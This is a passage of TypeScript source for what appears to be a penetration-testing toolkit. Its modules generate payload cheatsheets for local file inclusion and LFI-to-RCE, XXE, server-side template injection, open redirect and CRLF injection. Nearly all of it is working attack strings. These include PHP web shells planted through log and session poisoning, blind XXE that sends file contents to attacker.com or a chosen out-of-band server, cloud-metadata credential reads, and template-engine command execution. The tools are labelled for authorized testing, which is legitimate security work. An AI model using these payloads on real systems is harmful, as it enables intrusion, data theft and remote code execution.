                            `php://filter/read=string.rot13/resource=/etc/passwd`,
                            `php://filter/convert.iconv.utf-8.utf-16/resource=/etc/passwd`,
                            `php://filter/zlib.deflate/convert.base64-encode/resource=/etc/passwd`,
                            `php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode/resource=/etc/passwd`,
                            `php://filter/read=convert.base64-encode/resource=index.php`,
                            `php://input (POST: <?php system($_GET['c']); ?>)`,
                            `data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+`,
                            `data://text/plain,<?php system($_GET['c']); ?>`,
                            `expect://id`,
                            `phar://./archive.phar/file.txt`,
                            `phar://./archive.phar/shell.php`,
                            `zip://archive.zip#file.txt`,
                            `zip://archive.zip%23shell.php`,
                            `compress.zlib:///etc/passwd`,
                            `compress.bzip2:///etc/passwd`,
                        ],
                    },
                    {
                        title: 'LFI to RCE — Log Poisoning',
                        items: [
                            `User-Agent: <?php system($_GET['c']); ?>  →  ${dots}var/log/apache2/access.log&c=id`,
                            `User-Agent: <?php system($_GET['c']); ?>  →  ${dots}var/log/nginx/access.log&c=id`,
                            `User-Agent: <?php system($_GET['c']); ?>  →  ${dots}var/log/httpd/access_log&c=id`,
                            `User-Agent: <?php system($_GET['c']); ?>  →  ${dots}var/log/auth.log&c=id`,
                            `User-Agent: <?php system($_GET['c']); ?>  →  ${dots}var/log/vsftpd.log&c=id`,
                            `SSH: ssh '<?php system($_GET["c"]); ?>'@target  →  ${dots}var/log/auth.log&c=id`,
                            `Mail: send to /var/mail/user with PHP in body  →  ${dots}var/mail/user&c=id`,
                        ],
                    },
                    {
                        title: 'LFI to RCE — Proc & Sessions',
                        items: [
                            `${dots}proc/self/environ&c=id (User-Agent: <?php system($_GET['c']); ?>)`,
                            `${dots}proc/self/fd/0&c=id (stdin poisoning)`,
                            `${dots}proc/self/fd/1&c=id`,
                            `${dots}proc/self/fd/2&c=id`,
                            `${dots}tmp/sess_<PHPSESSID> (session poisoning)`,
                            `${dots}var/lib/php/sessions/sess_<PHPSESSID>`,
                            `${dots}var/lib/php5/sess_<PHPSESSID>`,
                            `session.upload_progress.name=<?php system($_GET['c']); ?>  →  ${dots}tmp/sess_<PHPSESSID>`,
                        ],
                    },
                    {
                        title: 'LFI to RCE — pearcmd / Wrappers',
                        items: [
                            `${dots}usr/local/lib/php/pearcmd.php&+config-create+/<?=system($_GET[0])?>+/tmp/shell.php`,
                            `${dots}usr/share/php/pearcmd.php&+config-create+/<?=system($_GET[0])?>+/tmp/shell.php`,
                            `${dots}usr/local/lib/php/pearcmd.php&+man_dir+/tmp`,
                            `php://filter/convert.base64-encode/resource=php://temp`,
                            `data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+&c=id`,
                        ],
                    },
                );
            }

            if (os === 'windows' || os === 'both') {
                sections.push(
                    {
                        title: 'Windows Target Files',
                        description: `Traversal depth: ${depth}`,
                        items: windowsFiles.slice(0, 16).map(f => `${winDots}${f}`),
                    },
                    {
                        title: 'Windows Encodings',
                        items: [
                            `..\\..\\..\\windows\\win.ini`,
                            `..%5c..%5c..%5cwindows%5cwin.ini`,
                            `..%255c..%255c..%255cwindows%255cwin.ini`,
                            `..%c0%af..%c0%af..%c0%afwindows/win.ini`,
                            `..%c1%9c..%c1%9c..%c1%9cwindows\\win.ini`,
                            `....\\\\....\\\\windows\\win.ini`,
                            `..\\..\\.\\..\\..\\windows\\win.ini`,
                            `file:///c:/windows/win.ini`,
                            `file://c:/windows/win.ini`,
                            `\\\\?\\c:\\windows\\win.ini (UNC)`,
                            `\\\\.\\c:\\windows\\win.ini (device path)`,
                            `C:\\Windows\\System32\\drivers\\etc\\hosts`,
                            `..\\..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts`,
                            `IIS short-name: /aspnet~1/web.config`,
                            `IIS short-name: /progra~1/`,
                        ],
                    },
                );
            }

            return cheatsheetResult('LFI/Path Traversal Cheatsheet', sections, {
                context: [{ label: 'Target OS', value: osLabels[os] ?? os }],
            });
        }, { label: 'LFI Payloads' }),
    },

    // =================XXE PAYLOADS=================
    {
        primaryInput: 'file', inputKind: 'text',
        execution: 'worker',
        manualByDefault: true,
        id: 'xxe-payload-generator',
        name: 'XXE Payload Generator',
        description: 'XML External Entity injection payloads (for authorized testing)',
        category: 'security',
        keywords: ['xxe', 'xml', 'external', 'entity', 'injection', 'dtd', 'oob'],
        recipeCompatible: false,
        inputs: [
            { name: 'file', type: 'text', label: 'File to Read', placeholder: '/etc/passwd', defaultValue: '/etc/passwd' },
            { name: 'oobUrl', type: 'text', label: 'OOB Server URL (optional)', placeholder: 'http://attacker.com' },
        ],
        execute: async (inputs) => wrapTool(() => {
            const file = S(inputs.file) || '/etc/passwd';
            const oob = S(inputs.oobUrl);

            const sections: CheatsheetSection[] = [
                {
                    title: 'Classic XXE (File Read)',
                    items: [
                        `<?xml version="1.0"?>\n<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file://${file}">]>\n<foo>&xxe;</foo>`,
                        `<?xml version="1.0"?>\n<!DOCTYPE foo [<!ELEMENT foo ANY>\n<!ENTITY xxe SYSTEM "file://${file}">]>\n<foo>&xxe;</foo>`,
                        `<?xml version="1.0"?>\n<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]>\n<foo>&xxe;</foo>`,
                        `<?xml version="1.0" encoding="UTF-8"?>\n<!DOCTYPE foo [<!ENTITY xxe PUBLIC "x" "file://${file}">]>\n<foo>&xxe;</foo>`,
                    ],
                },
                {
                    title: 'PHP Wrappers',
                    items: [
                        `<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=${file}">`,
                        `<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=${file}">`,
                        `<!ENTITY xxe SYSTEM "php://filter/zlib.deflate/convert.base64-encode/resource=${file}">`,
                        `<!ENTITY xxe SYSTEM "expect://id">`,
                        `<!ENTITY xxe SYSTEM "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+">`,
                    ],
                },
                {
                    title: 'SSRF via XXE',
                    items: [
                        `<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">`,
                        `<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">`,
                        `<!ENTITY xxe SYSTEM "http://100.100.100.200/latest/meta-data/">`,
                        `<!ENTITY xxe SYSTEM "http://localhost:8080/admin">`,
                        `<!ENTITY xxe SYSTEM "http://127.0.0.1:9200/_search">`,
                        `<!ENTITY xxe SYSTEM "gopher://localhost:6379/_INFO">`,
                        `<!ENTITY xxe SYSTEM "netdoc:///etc/passwd">`,
                        `<!ENTITY xxe SYSTEM "jar:http://localhost:8080/x.jar!/">`,
                    ],
                },
                {
                    title: 'Blind XXE (Parameter Entities)',
                    items: [
                        `<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://attacker.com/evil.dtd">%xxe;]>`,
                        `<!DOCTYPE foo [<!ENTITY % file SYSTEM "file://${file}">\n<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?x=%file;'>">\n%eval;%exfil;]>`,
                        `<!DOCTYPE foo [<!ENTITY % file SYSTEM "file://${file}">\n<!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">%dtd;]>`,
                    ],
                },
                {
                    title: 'Local DTD / No Outbound',
                    items: [
                        `<!DOCTYPE foo [<!ENTITY % local_dtd SYSTEM "file:///usr/share/xml/fontconfig/fonts.dtd">\n<!ENTITY % expr 'aaa)>\n<!ENTITY &#x25; file SYSTEM "file://${file}">\n<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">\n&#x25;eval;\n&#x25;error;\n<!ELEMENT aa (bb'>\n%local_dtd;]>`,
                        `<!DOCTYPE foo [<!ENTITY % local_dtd SYSTEM "file:///usr/share/xml/fontconfig/fonts.dtd">%local_dtd;]>`,
                        `<!DOCTYPE foo [<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">%local_dtd;]>`,
                    ],
                },
                {
                    title: 'Document Formats (DOCX / XLSX / SVG)',
                    items: [
                        `DOCX/XLSX: unzip, edit word/document.xml or xl/sharedStrings.xml, inject DOCTYPE, rezip.`,
                        `<?xml version="1.0"?>\n<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file://${file}">]>\n<svg xmlns="http://www.w3.org/2000/svg">&xxe;</svg>`,
                        `<?xml version="1.0"?>\n<!DOCTYPE svg [<!ENTITY % file SYSTEM "file://${file}">\n<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://attacker.com/?x=%file;'>">\n%eval;%exfil;]>`,
                    ],
                },
                {
                    title: 'SAML / SOAP',
                    items: [
                        `SAML: inject DOCTYPE into the SAMLResponse XML, then reference &xxe; inside an AttributeValue.`,
                        `<?xml version="1.0"?>\n<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file://${file}">]>\n<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol"><saml:AttributeValue>&xxe;</saml:AttributeValue></samlp:Response>`,
                        `<?xml version="1.0"?>\n<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file://${file}">]>\n<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body>&xxe;</soap:Body></soap:Envelope>`,
                    ],
                },
            ];

            if (oob) {
                sections.push({
                    title: 'OOB Data Exfiltration',
                    items: [
                        `<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "${oob}/xxe.dtd">%xxe;]>`,
                        `# Save as xxe.dtd on your server:\n<!ENTITY % file SYSTEM "file://${file}">\n<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM '${oob}/?data=%file;'>">\n%eval;\n%exfiltrate;`,
                        `# FTP exfiltration (xxe.dtd):\n<!ENTITY % file SYSTEM "file://${file}">\n<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'ftp://${oob.replace(/^https?:\/\//, '')}/%file;'>">\n%eval;%exfil;`,
                        `# DNS exfiltration (xxe.dtd):\n<!ENTITY % file SYSTEM "file://${file}">\n<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://%file;.attacker.example/'>">\n%eval;%exfil;`,
                    ],
                });
            }

            sections.push(
                {
                    title: 'Error-Based XXE',
                    items: [
                        `<!ENTITY % file SYSTEM "file://${file}">\n<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">\n%eval;%error;`,
                        `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///nonexistent/${file}">]>\n<foo>&xxe;</foo>`,
                    ],
                },
                {
                    title: 'XInclude Attack',
                    items: [
                        `<foo xmlns:xi="http://www.w3.org/2001/XInclude">\n<xi:include parse="text" href="file://${file}"/></foo>`,
                        `<foo xmlns:xi="http://www.w3.org/2001/XInclude">\n<xi:include parse="text" href="http://169.254.169.254/latest/meta-data/"/></foo>`,
                    ],
                },
                {
                    title: 'Denial of Service',
                    items: [
                        `Billion Laughs:\n<?xml version="1.0"?>\n<!DOCTYPE lolz [<!ENTITY lol "lol"><!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">\n<!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">\n<!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">]>\n<lolz>&lol4;</lolz>`,
                        `Quadratic Blowup: <!DOCTYPE foo [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;">]><foo>&b;</foo>`,
                    ],
                },
            );

            return cheatsheetResult('XXE Payload Generator', sections, {
                context: [
                    { label: 'Target File', value: file },
                    ...(oob ? [{ label: 'OOB Server', value: oob }] : []),
                ],
            });
        }, { label: 'XXE Payloads' }),
    },

    // =================SSTI PAYLOADS=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'ssti-payload-generator',
        name: 'SSTI Payload Generator',
        description: 'Server-Side Template Injection payloads (for authorized testing)',
        category: 'security',
        recipeCompatible: false,
        keywords: ['ssti', 'template', 'injection', 'jinja', 'twig', 'freemarker'],
        inputs: [
            {
                name: 'engine',
                type: 'select',
                label: 'Template Engine',
                defaultValue: 'all',
                options: [
                    { label: 'All Engines', value: 'all' },
                    { label: 'Jinja2 (Python)', value: 'jinja2' },
                    { label: 'Django (Python)', value: 'django' },
                    { label: 'Tornado (Python)', value: 'tornado' },
                    { label: 'Mako (Python)', value: 'mako' },
                    { label: 'Twig (PHP)', value: 'twig' },
                    { label: 'Smarty (PHP)', value: 'smarty' },
                    { label: 'Freemarker (Java)', value: 'freemarker' },
                    { label: 'Velocity (Java)', value: 'velocity' },
                    { label: 'Thymeleaf (Java)', value: 'thymeleaf' },
                    { label: 'Spring SpEL (Java)', value: 'spel' },
                    { label: 'Pebble (Java)', value: 'pebble' },
                    { label: 'ERB (Ruby)', value: 'erb' },
                    { label: 'Liquid (Ruby)', value: 'liquid' },
                    { label: 'Nunjucks (Node)', value: 'nunjucks' },
                    { label: 'Handlebars (Node)', value: 'handlebars' },
                    { label: 'EJS (Node)', value: 'ejs' },
                    { label: 'Pug (Node)', value: 'jade' },
                    { label: 'Go Templates', value: 'go' },
                    { label: 'Mustache', value: 'mustache' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const engine = S(inputs.engine, 'all');

            const payloads: Record<string, string[]> = {
                'jinja2': [
                    '{{7*7}}',
                    '{{7*\'7\'}}',
                    '{{config}}',
                    '{{config.items()}}',
                    '{{self.__dict__}}',
                    '{{request.environ}}',
                    '{{request.application.__globals__}}',
                    "{{''.__class__}}",
                    "{{''.__class__.__mro__}}",
                    "{{''.__class__.__mro__[1].__subclasses__()}}",
                    "{{''.__class__.__base__.__subclasses__()}}",
                    "{{request.application.__globals__.__builtins__}}",
                    "{{cycler.__init__.__globals__.os.popen('id').read()}}",
                    "{{joiner.__init__.__globals__.os.popen('id').read()}}",
                    "{{namespace.__init__.__globals__.os.popen('id').read()}}",
                    "{{lipsum.__globals__.os.popen('id').read()}}",
                    "{{lipsum.__globals__.__builtins__['__import__']('os').popen('id').read()}}",
                    "{%for x in ().__class__.__base__.__subclasses__()%}{%if x.__name__=='catch_warnings'%}{{x()._module.__builtins__['__import__']('os').popen('id').read()}}{%endif%}{%endfor%}",
                    "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
                    "{{get_flashed_messages.__globals__.__builtins__.open('/etc/passwd').read()}}",
                    "{{request|attr('application')|attr('\\x5f\\x5fglobals\\x5f\\x5f')|attr('\\x5f\\x5fgetitem\\x5f\\x5f')('__builtins__')|attr('__getitem__')('__import__')('os')|attr('popen')('id')|attr('read')()}}",
                    "{{''.__class__.__mro__[1].__subclasses__()[40]('/etc/passwd').read()}}",
                    "{% print(7*7) %}",
                    "{{url_for.__globals__['os'].popen('id').read()}}",
                    "{{range.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}",
                ],
                'twig': [
                    '{{7*7}}',
                    '{{7*\'7\'}}',
                    '{{dump(app)}}',
                    '{{app.request.server.all|join(\',\')}}',
                    '{{_self}}',
                    '{{_self.env}}',
                    '{{_self.env.display("id")}}',
                    '{{["id"]|filter("system")}}',
                    '{{["id"]|map("system")|join}}',
                    '{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}',
                    '{{_self.env.setCache("ftp://attacker.com/")}}{{_self.env.loadTemplate("backdoor")}}',
                    "{{'/etc/passwd'|file_excerpt(1,30)}}",
                ],
                'freemarker': [
                    '${7*7}',
                    '${7*"7"}',
                    '${.version}',
                    '${.data_model}',
                    '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
                    '<#assign ob="freemarker.template.utility.ObjectConstructor"?new()>${ob("java.lang.ProcessBuilder","id").start()}',
                    '[#assign ex="freemarker.template.utility.Execute"?new()]${ex("id")}',
                    '${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve(\'/etc/passwd\').toURL().openStream().readAllBytes()?join(\" \")}',
                    '<#list .data_model as key, value>${key}=${value}</#list>',
                ],
                'velocity': [
                    '#set($x=7*7)${x}',
                    '$class.inspect("java.lang.Runtime")',
                    '$class.inspect("java.lang.Runtime").type',
                    '$class.inspect("java.lang.Runtime").type.getRuntime()',
                    '$class.inspect("java.lang.Runtime").type.getRuntime().exec("id")',
                    '#set($rt=$class.inspect("java.lang.Runtime").type.getRuntime())#set($proc=$rt.exec("id"))#set($out=$proc.getInputStream())#foreach($i in [1..$out.available()])$chr.toChars($out.read())#end',
                    '#set($e="e")$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")',
                ],
                'smarty': [
                    '{php}echo 7*7;{/php}',
                    '{math equation="7*7"}',
                    '{self::getStreamVariable("file:///etc/passwd")}',
                    '{Smarty_Internal_Write_File::writeFile("/tmp/pwned","test",self::clearConfig())}',
                    '{system("id")}',
                    '{if system("id")}{/if}',
                    '{fetch file="/etc/passwd"}',
                    '{include file="/etc/passwd"}',
                ],
                'mako': [
                    '${7*7}',
                    '<%import os%>${os.popen("id").read()}',
                    '${self.module.cache.util.os.popen("id").read()}',
                ],
                'erb': [
                    '<%= 7*7 %>',
                    '<%= system("id") %>',
                    '<%= `id` %>',
                    '<%= IO.popen("id").readlines() %>',
                    '<%= require "open3"; Open3.capture2("id") %>',
                ],
                'pebble': [
                    '{{7*7}}',
                    '{{ variable.getClass().forName("java.lang.Runtime").getRuntime().exec("id") }}',
                ],
                'jade': [
                    '#{7*7}',
                    '-var x = root.process.mainModule.require("child_process").execSync("id").toString()',
                    '-var x = global.process.mainModule.require("child_process").execSync("id").toString()',
                    '= 7*7',
                    '#{root.process.mainModule.require("child_process").execSync("id").toString()}',
                ],
                'django': [
                    '{{7*7}}',
                    '{{settings.SECRET_KEY}}',
                    '{{settings.DATABASES}}',
                    '{{settings.ALLOWED_HOSTS}}',
                    '{% debug %}',
                    '{% load debug %}{% debug %}',
                    '{{request.META}}',
                    '{{request.META.SECRET_KEY}}',
                ],
                'tornado': [
                    '{{7*7}}',
                    "{{'7'*7}}",
                    '{{handler.settings}}',
                    '{% import os %}{{os.popen("id").read()}}',
                    '{{handler.application.settings}}',
                ],
                'thymeleaf': [
                    '${7*7}',
                    "${T(java.lang.Runtime).getRuntime().exec('id')}",
                    "${T(java.lang.Runtime).getRuntime().exec(new String[]{'/bin/sh','-c','id'})}",
                    '__${T(java.lang.Runtime).getRuntime().exec("id")}__::.x',
                    '[[${T(java.lang.Runtime).getRuntime().exec("id")}]]',
                    '${T(org.springframework.util.StreamUtils).copyToString(T(java.lang.Runtime).getRuntime().exec("id").getInputStream(), T(java.nio.charset.StandardCharsets).UTF_8)}',
                    '${#rt = @java.lang.Runtime@getRuntime()} ${#rt.exec("id")}',
                ],
                'spel': [
                    '${7*7}',
                    '#{7*7}',
                    '*{7*7}',
                    "${T(java.lang.Runtime).getRuntime().exec('id')}",
                    "${new String(T(java.lang.Runtime).getRuntime().exec('id').getInputStream().readAllBytes())}",
                    "${''.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null).exec('id')}",
                    "${T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec('id').getInputStream())}",
                ],
                'nunjucks': [
                    '{{7*7}}',
                    "{{''.constructor.constructor('return process')().mainModule.require('child_process').execSync('id')}}",
                    "{{range.constructor('return process')().mainModule.require('child_process').execSync('id')}}",
                    '{{cycler}}',
                    '{{self}}',
                    '{{[].constructor.constructor("return process")().mainModule.require("child_process").execSync("id")}}',
                ],
                'handlebars': [
                    '{{7*7}}',
                    '{{#with "s" as |string|}}{{string.sub}}{{/with}}',
                    '{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}{{#with string.split as |codelist|}}{{this.pop}}{{this.push "return require(\'child_process\').execSync(\'id\');"}}{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}',
                    '{{#with "s" as |string|}}{{#with "e"}}{{#with split as |conslist|}}{{this.pop}}{{this.push (lookup string.sub "constructor")}}{{this.pop}}{{#with string.split as |codelist|}}{{this.pop}}{{this.push "return process"}}{{this.pop}}{{#each conslist}}{{#with (string.sub.apply 0 codelist)}}{{this}}{{/with}}{{/each}}{{/with}}{{/with}}{{/with}}{{/with}}',
                ],
                'ejs': [
                    '<%= 7*7 %>',
                    "<%= process.mainModule.require('child_process').execSync('id') %>",
                    "<%= global.process.mainModule.require('child_process').execSync('id') %>",
                    "<%= require('child_process').execSync('id') %>",
                ],
                'liquid': [
                    '{{7*7}}',
                    "{{'7' | plus: 7}}",
                    '{{settings}}',
                    '{{self}}',
                    "{% include 'file:///etc/passwd' %}",
                    '{{shop}}',
                    '{{customer}}',
                ],
                'go': [
                    '{{.}}',
                    '{{printf "%v" .}}',
                    '{{range $k, $v := .}}{{$k}}={{$v}}{{end}}',
                    '{{html .}}',
                    '{{js .}}',
                    '{{urlquery .}}',
                ],
                'mustache': [
                    '{{7*7}}',
                    '{{.}}',
                    '{{#x}}{{/x}}',
                    '{{>partial}}',
                    '{{=<% %>=}}<%7*7%>',
                ],
            };

            const engineLabels: Record<string, string> = {
                jinja2: 'Jinja2 (Python)',
                django: 'Django (Python)',
                tornado: 'Tornado (Python)',
                mako: 'Mako (Python)',
                twig: 'Twig (PHP)',
                smarty: 'Smarty (PHP)',
                freemarker: 'Freemarker (Java)',
                velocity: 'Velocity (Java)',
                thymeleaf: 'Thymeleaf (Java)',
                spel: 'Spring SpEL (Java)',
                pebble: 'Pebble (Java)',
                erb: 'ERB (Ruby)',
                liquid: 'Liquid (Ruby)',
                nunjucks: 'Nunjucks (Node)',
                handlebars: 'Handlebars (Node)',
                ejs: 'EJS (Node)',
                jade: 'Pug (Node)',
                go: 'Go Templates',
                mustache: 'Mustache',
            };

            const sections: CheatsheetSection[] = engine === 'all'
                ? Object.entries(payloads).map(([name, list]) => ({ title: engineLabels[name] ?? name, items: list }))
                : [{ title: engineLabels[engine] ?? engine, items: payloads[engine] || [] }];

            return cheatsheetResult('SSTI Payload Generator', sections, {
                context: [{ label: 'Template Engine', value: engine === 'all' ? 'All Engines' : (engineLabels[engine] ?? engine) }],
                note: 'Detection: {{7*7}} or ${7*7} should return 49.',
            });
        }, { label: 'SSTI Payloads' }),
    },

    // =================OPEN REDIRECT=================
    {
        primaryInput: 'target', inputKind: 'text',
        execution: 'worker',
        manualByDefault: true,
        id: 'open-redirect-cheatsheet',
        name: 'Open Redirect Cheatsheet',
        description: 'URL redirect bypass payloads (for authorized testing)',
        category: 'security',
        recipeCompatible: false,
        keywords: ['redirect', 'open', 'url', 'bypass', 'ssrf'],
        informational: true,
        inputs: [
            { name: 'target', type: 'text', label: 'Redirect Target', placeholder: 'https://evil.com', defaultValue: 'https://evil.com' },
            {
                name: 'category',
                type: 'select',
                label: 'Payload Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Basic Bypasses', value: 'basic' },
                    { label: 'Encoding Bypasses', value: 'encoding' },
                    { label: 'Domain / Path Tricks', value: 'domain' },
                    { label: 'OAuth redirect_uri', value: 'oauth' },
                    { label: 'Common Parameters', value: 'params' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const target = S(inputs.target) || 'https://evil.com';
            const category = S(inputs.category, 'all');
            const host = target.replace(/^https?:\/\//, '').replace(/\/.*$/, '');

            const basic = [
                `//evil.com`,
                `//evil.com/`,
                `\\/\\/evil.com`,
                `/\\evil.com`,
                `/\\/evil.com`,
                `//evil.com/%2f..`,
                `https:evil.com`,
                `https:/evil.com`,
                `https:///evil.com`,
                `////evil.com`,
                `//evil.com\\@legit.com`,
                `//legit.com\\@evil.com`,
                `https://legit.com@evil.com`,
                `https://evil.com#legit.com`,
                `https://evil.com?legit.com`,
                `https://evil.com\\@legit.com`,
                `javascript:alert(document.domain)`,
                `data:text/html,<script>location='https://evil.com'</script>`,
                target,
            ];

            const encoding = [
                `%2f%2fevil.com`,
                `%2F%2Fevil.com`,
                `%5c%5cevil.com`,
                `%68%74%74%70%3a%2f%2fevil.com`,
                `%68%74%74%70%73%3a%2f%2fevil.com`,
                `%2568%2574%2574%2570%253a%252f%252fevil.com`,
                `https%3a%2f%2fevil.com`,
                `https%253a%252f%252fevil.com`,
                `%09//evil.com`,
                `%0d%0a//evil.com`,
                `https://evil.com%2f%2e%2e`,
                `https://evil.com/%2e%2e/`,
                `//evil.com/%09`,
                `//evil.com/%00`,
                `//evil.com%23.legit.com`,
                `//evil.com%2f@legit.com`,
            ];

            const domain = [
                `https://evil.com.legit.com`,
                `https://legit.com.evil.com`,
                `https://legit.com@evil.com`,
                `https://evil.com#@legit.com`,
                `https://evil.com?.legit.com`,
                `https://evil.com&legit.com`,
                `https://legit.com%00.evil.com`,
                `https://evil.com%2elegit.com`,
                `https://evil.com\\legit.com`,
                `https://evil.com:80@legit.com`,
                `https://evil.com:443#@legit.com`,
                `https://legit.com/../evil.com`,
                `https://legit.com/..%2fevil.com`,
                `https://legit.com%2f..%2fevil.com`,
                `https://evil.com/..;/legit.com`,
                `https://evil.com;@legit.com`,
            ];

            const oauth = [
                `redirect_uri=https://evil.com`,
                `redirect_uri=https://legit.com@evil.com`,
                `redirect_uri=https://legit.com.evil.com`,
                `redirect_uri=https://legit.com/../evil.com`,
                `redirect_uri=https://legit.com%2f..%2fevil.com`,
                `redirect_uri=https://evil.com#@legit.com`,
                `redirect_uri=https://evil.com?x=legit.com`,
                `redirect_uri=https://evil.com\\@legit.com`,
                `redirect_uri=//evil.com`,
                `redirect_uri=/\evil.com`,
                `redirect_uri=https://legit.com%00.evil.com`,
                `redirect_uri=https://legit.com%09.evil.com`,
                `redirect_uri=https://legit.com%0d%0aLocation:%20https://evil.com`,
                `redirect_uri=https://evil.com&response_type=token`,
                `redirect_uri=https://evil.com/oauth/callback`,
            ];

            const params = [
                'url=', 'redirect=', 'redirect_uri=', 'redirect_url=', 'next=', 'return=',
                'returnUrl=', 'return_url=', 'returnTo=', 'return_to=', 'continue=', 'continueUrl=',
                'dest=', 'destination=', 'target=', 'to=', 'goto=', 'out=', 'link=', 'href=',
                'callback=', 'callbackUrl=', 'success=', 'failure=', 'checkout_url=', 'image_url=',
                'view=', 'forward=', 'service=', 'u=', 'r=', 'q=',
            ];

            const sections: CheatsheetSection[] = [];
            if (category === 'all' || category === 'basic') sections.push({ title: 'Basic Bypasses', items: basic });
            if (category === 'all' || category === 'encoding') sections.push({ title: 'Encoding Bypasses', items: encoding });
            if (category === 'all' || category === 'domain') sections.push({ title: 'Domain / Path Tricks', items: domain });
            if (category === 'all' || category === 'oauth') sections.push({ title: 'OAuth redirect_uri', items: oauth });
            if (category === 'all' || category === 'params') sections.push({ title: 'Common Parameters', items: params });

            return cheatsheetResult('Open Redirect Cheatsheet', sections, {
                context: [
                    { label: 'Redirect Target', value: target },
                    { label: 'Host', value: host },
                ],
                note: 'Test with: ?url=, ?redirect=, ?next=, ?return= — then vary encoding and host placement.',
            });
        }, { label: 'Open Redirect' }),
    },

    // =================CRLF INJECTION=================
    {
        execution: 'worker',
        manualByDefault: true,
        id: 'crlf-injection-cheatsheet',
        name: 'CRLF Injection Cheatsheet',
        description: 'Carriage Return Line Feed injection payloads (for authorized testing)',
        category: 'security',
        recipeCompatible: false,
        keywords: ['crlf', 'header', 'injection', 'http', 'response', 'splitting'],
        informational: true,
        inputs: [
            {
                name: 'category',
                type: 'select',
                label: 'Payload Category',
                defaultValue: 'all',
                options: [
                    { label: 'All Categories', value: 'all' },
                    { label: 'Basic Payloads', value: 'basic' },
                    { label: 'Header Injection', value: 'headers' },
                    { label: 'Response Splitting', value: 'splitting' },
                    { label: 'Encoded Variations', value: 'encoded' },
                    { label: 'Request Smuggling', value: 'smuggling' },
                    { label: 'Injection Points', value: 'points' },
                    { label: 'Impact / Exploitation', value: 'impact' },
                    { label: 'HTTP/2 & HTTP/3', value: 'http2' },
                ],
            },
        ],
        execute: async (inputs) => wrapTool(() => {
            const category = S(inputs.category, 'all');

            const sections = {
                'basic': {
                    title: 'Basic CRLF Payloads',
                    items: [
                        '%0d%0a',
                        '%0a',
                        '%0d',
                        '%0d%0a%0d%0a',
                        '%0d%0a%09',
                        '%0d%0a%20',
                        '%0a%0d',
                        '%0d%0a%0d%0a%0d%0a',
                        '\\r\\n',
                        '\\r',
                        '\\n',
                        '\\r\\n\\r\\n',
                        '\r\n',
                        '\n',
                        '\r',
                    ]
                },
                'headers': {
                    title: 'Header Injection',
                    items: [
                        '%0d%0aSet-Cookie:crlf=injection',
                        '%0d%0aSet-Cookie:session=attacker%0d%0a',
                        '%0d%0aSet-Cookie:session=attacker;Path=/;Domain=.legit.com',
                        '%0d%0aX-Injected-Header:value',
                        '%0d%0aLocation:https://evil.com',
                        '%0d%0aContent-Type:text/html',
                        '%0d%0aContent-Length:0',
                        '%0d%0aContent-Length:999',
                        '%0d%0aX-XSS-Protection:0',
                        '%0d%0aX-Content-Type-Options:',
                        '%0d%0aAccess-Control-Allow-Origin:*',
                        '%0d%0aAccess-Control-Allow-Credentials:true',
                        '%0d%0aCache-Control:no-cache',
                        '%0d%0aRefresh:0;url=https://evil.com',
                        '%0d%0aContent-Security-Policy:default-src *',
                        '%0d%0aStrict-Transport-Security:max-age=0',
